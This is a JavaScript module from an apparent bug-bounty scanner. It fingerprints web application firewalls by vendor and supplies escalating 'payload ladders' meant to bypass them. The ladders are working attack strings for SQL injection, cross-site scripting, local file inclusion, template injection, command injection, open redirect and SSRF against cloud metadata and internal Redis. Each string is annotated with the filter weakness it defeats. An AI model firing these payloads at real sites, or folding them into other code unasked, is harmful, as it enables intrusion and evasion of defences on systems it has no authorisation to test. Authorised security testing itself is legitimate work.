'use strict';

/**
 * NEXUS-BOUNTY :: edge-filter (WAF) model + payload ladders
 * ---------------------------------------------------------------------------
 * A suite that cannot tell "not vulnerable" from "the edge ate my payload" is
 * worse than no suite: it reports clean on a target it never actually tested.
 * Every check in lib/scripts/suites runs its payloads through a ladder and
 * records one of three outcomes per variant:
 *
 *   blocked  — the response matches a filter signature
 *   passed   — the app answered (signal may or may not be there)
 *   error    — transport failure
 *
 * The ladder order matters: identity first (cheapest, and the only variant a
 * report should quote), then encodings that defeat different decoder models.
 * When a variant gets through, the session stores the winning rung so the next
 * check on the same target starts there instead of re-discovering the filter.
 */

const SIGNATURES = [
  {
    id: 'incident-id',
    vendor: 'Generic/Chinese NGFW',
    test: (body) => /incident ID is:?\s*\d{6,}/i.test(body) || /This page can't be displayed\.\s*Contact support/i.test(body),
  },
  {
    id: 'cloudflare',
    vendor: 'Cloudflare',
    test: (body, headers) =>
      /Attention Required!|cf-error-details|cloudflare|cf_chl_/i.test(body) || Boolean(headers['cf-ray']),
  },
  {
    id: 'akamai',
    vendor: 'Akamai',
    test: (body) => /Reference #\d+\.[0-9a-f]+\.\d+/i.test(body) || /akamai/i.test(body),
  },
  {
    id: 'sucuri',
    vendor: 'Sucuri',
    test: (body) => /Sucuri WebSite Firewall|sucuri_cloudproxy|Access Denied - Sucuri/i.test(body),
  },
  {
    id: 'incapsula',
    vendor: 'Imperva',
    test: (body, headers) => /incap_ses|visid_incap|Incapsula incident/i.test(body) || Boolean(headers['x-iinfo']),
  },
  {
    id: 'f5',
    vendor: 'F5 BIG-IP ASM',
    test: (body) => /The requested URL was rejected|support ID is|BIG-IP/i.test(body),
  },
  {
    id: 'barracuda',
    vendor: 'Barracuda',
    test: (body) => /BARRACUDA|barra_counter_session/i.test(body),
  },
  {
    id: 'fortiweb',
    vendor: 'FortiWeb',
    test: (body) => /FortiWeb|fgd_icon|\.fgd_/i.test(body),
  },
  {
    id: 'aws',
    vendor: 'AWS WAF',
    test: (body, headers) => /Request blocked/i.test(body) && Boolean(headers['x-amzn-requestid'] || headers['x-amz-cf-id']),
  },
  {
    id: 'modsecurity',
    vendor: 'ModSecurity / CRS',
    test: (body, headers, status) =>
      (status === 406 || status === 403) && /Not Acceptable|ModSecurity|NAXSI|Request denied|Access denied/i.test(body),
  },
  {
    id: 'safe-dog',
    vendor: 'SafeDog',
    test: (body) => /safedog|waf\.51\.la/i.test(body),
  },
  {
    id: 'wallarm',
    vendor: 'Wallarm',
    test: (body, headers) => Boolean(headers['x-wallarm-waf']) || /wallarm/i.test(body),
  },
];

/** Response shapes that mean "the edge answered, not the app". */
function detect(response) {
  const body = String(response?.body || '').slice(0, 16 * 1024);
  const headers = response?.headers || {};
  const status = Number(response?.status) || 0;
  for (const signature of SIGNATURES) {
    try {
      if (signature.test(body, headers, status)) {
        return { blocked: true, vendor: signature.vendor, signature: signature.id, status };
      }
    } catch (_) {
      /* a broken signature must not mask a real response */
    }
  }
  return { blocked: false, vendor: '', signature: '', status };
}

/**
 * Payload ladders. Each rung is a function of the base payload so a caller can
 * keep its own marker; `wrap` produces the string sent for that rung.
 * `note` is what the report prints so a reviewer knows why a rung exists.
 */
const LADDERS = {
  sqli: [
    { id: 'identity', note: 'single quote, the canonical terminator', wrap: (p) => p },
    { id: 'comment', note: 'quote + comment to swallow the trailing SQL', wrap: (p) => `${p}'-- -` },
    { id: 'hash-comment', note: 'MySQL # comment (no trailing space needed)', wrap: (p) => `${p}'#` },
    { id: 'case-mix', note: 'keyword case change defeats case-sensitive rules', wrap: (p) => `${p}' aNd '1'='1` },
    { id: 'inline-comment', note: 'versioned comment between keyword tokens', wrap: (p) => `${p}'/*!50000UNION*/SELECT NULL-- -` },
    { id: 'backslash', note: 'backslash quote breaks the surrounding literal', wrap: (p) => `${p}\\'` },
    { id: 'double-encode', note: 'double URL encoding for single-decode filters', wrap: (p) => `${p}%2527` },
    { id: 'wide-byte', note: 'GBK wide-byte quote for charset-mismatch filters', wrap: (p) => `${p}%bf%27` },
    { id: 'newline-space', note: 'newline as whitespace between tokens', wrap: (p) => `${p}'%0aAND%0a'1'='1` },
    { id: 'hex-literal', note: 'hex literal instead of quoted string', wrap: (p) => `${p}' AND 0x31=0x31-- -` },
  ],
  xss: [
    { id: 'identity', note: 'script tag', wrap: (p) => `<script>alert(${p})</script>` },
    { id: 'img', note: 'img/onerror, no script keyword', wrap: (p) => `<img src=x onerror=alert(${p})>` },
    { id: 'svg', note: 'svg onload, slash-separated attributes', wrap: (p) => `<svg/onload=alert(${p})>` },
    { id: 'case-mix', note: 'mixed-case tag name', wrap: (p) => `<ScRiPt>alert(${p})</ScRiPt>` },
    { id: 'entity', note: 'HTML entity inside the handler argument', wrap: (p) => `<img src=x onerror=alert&#40;${p}&#41;>` },
    { id: 'tag-split', note: 'nested tag split for strip-once filters', wrap: (p) => `<scr<script>ipt>alert(${p})</scr</script>ipt>` },
    { id: 'mutation', note: 'mXSS namespace confusion', wrap: (p) => `<math><mtext><table><mglyph><svg><mtext><style><img src=x onerror=alert(${p})>` },
    { id: 'attr-break', note: 'breaks out of a quoted attribute first', wrap: (p) => `"><img src=x onerror=alert(${p})>` },
    { id: 'js-uri', note: 'javascript: URI for href sinks', wrap: (p) => `javascript:alert(${p})` },
    { id: 'srcdoc', note: 'iframe srcdoc for tag-allowlist filters', wrap: (p) => `<iframe srcdoc="<script>alert(${p})</script>">` },
  ],
  lfi: [
    { id: 'identity', note: 'relative traversal to /etc/passwd', wrap: () => '../../../../../../etc/passwd' },
    { id: 'double-slash', note: '....// survives a single ../ strip', wrap: () => '....//....//....//....//....//etc/passwd' },
    { id: 'url-encoded', note: 'fully URL-encoded traversal', wrap: () => '%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd' },
    { id: 'double-encoded', note: 'double-encoded for single-decode filters', wrap: () => '%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd' },
    { id: 'absolute', note: 'absolute path, no traversal tokens at all', wrap: () => '/etc/passwd' },
    { id: 'backslash', note: 'Windows path traversal', wrap: () => '..\\..\\..\\..\\windows\\win.ini' },
    { id: 'php-filter', note: 'php://filter base64 source disclosure', wrap: () => 'php://filter/convert.base64-encode/resource=index.php' },
    { id: 'null-byte', note: 'NUL truncation for old PHP', wrap: () => '../../../../../../etc/passwd%00' },
  ],
  ssti: [
    { id: 'identity', note: 'Jinja/Twig arithmetic', wrap: (p) => `{{${p}*${p}}}` },
    { id: 'dollar', note: 'JSP/EL arithmetic', wrap: (p) => `\${${p}*${p}}` },
    { id: 'erb', note: 'ERB arithmetic', wrap: (p) => `<%= ${p}*${p} %>` },
    { id: 'ruby', note: 'Ruby interpolation', wrap: (p) => `#{${p}*${p}}` },
    { id: 'freemarker', note: 'FreeMarker arithmetic', wrap: (p) => `\${${p}*${p}}` },
    { id: 'smarty', note: 'Smarty math', wrap: (p) => `{${p}*${p}}` },
    { id: 'ng', note: 'Angular expression', wrap: (p) => `{{${p}*${p}}}` },
  ],
  cmdi: [
    { id: 'semicolon', note: 'semicolon separator', wrap: (p) => `${p};id` },
    { id: 'pipe', note: 'pipe separator', wrap: (p) => `${p}|id` },
    { id: 'and', note: 'logical AND separator', wrap: (p) => `${p}&&id` },
    { id: 'newline', note: 'newline as command separator', wrap: (p) => `${p}%0aid` },
    { id: 'backtick', note: 'backtick substitution', wrap: (p) => `${p};\`id\`` },
    { id: 'dollar', note: 'command substitution', wrap: (p) => `${p};$(id)` },
    { id: 'space-tab', note: 'tab instead of space before the argument', wrap: (p) => `${p};%09id` },
  ],
  redirect: [
    { id: 'scheme-relative', note: 'protocol-relative URL', wrap: () => '//example.org/nexus' },
    { id: 'absolute', note: 'absolute https URL', wrap: () => 'https://example.org/nexus' },
    { id: 'backslash', note: 'backslash confusion parsed as // by browsers', wrap: () => '/\\example.org/nexus' },
    { id: 'encoded-slash', note: 'encoded slashes for naive prefix checks', wrap: () => 'https:%2f%2fexample.org/nexus' },
    { id: 'userinfo', note: 'allowlisted host as userinfo', wrap: () => 'https://target.example@example.org/nexus' },
    { id: 'triple-slash', note: 'triple slash normalisation', wrap: () => '///example.org/nexus' },
  ],
  ssrf: [
    { id: 'loopback', note: 'the target fetching its own listener', wrap: (p) => `http://127.0.0.1:${p}/` },
    { id: 'localhost', note: 'hostname form of loopback', wrap: (p) => `http://localhost:${p}/` },
    { id: 'decimal', note: 'decimal-encoded loopback address', wrap: () => 'http://2130706433/' },
    { id: 'ipv6', note: 'IPv6 loopback', wrap: (p) => `http://[::1]:${p}/` },
    { id: 'metadata', note: 'cloud metadata endpoint (read-only GET)', wrap: () => 'http://169.254.169.254/latest/meta-data/' },
    { id: 'gopher', note: 'gopher for Redis/MySQL smuggling', wrap: () => 'gopher://127.0.0.1:6379/_INFO' },
  ],
};

/**
 * Pick the next rung for a class. `skip` is the set of rung ids already tried,
 * `startAt` is the session's learned rung for this class (so a second point on
 * the same target does not re-walk a ladder the edge already answered).
 */
function ladderFor(className, startAt = 0) {
  const ladder = LADDERS[className] || [];
  if (!ladder.length) return [];
  const start = Number.isInteger(startAt) && startAt > 0 && startAt < ladder.length ? startAt : 0;
  return [...ladder.slice(start), ...ladder.slice(0, start)];
}

module.exports = { detect, LADDERS, ladderFor, SIGNATURES };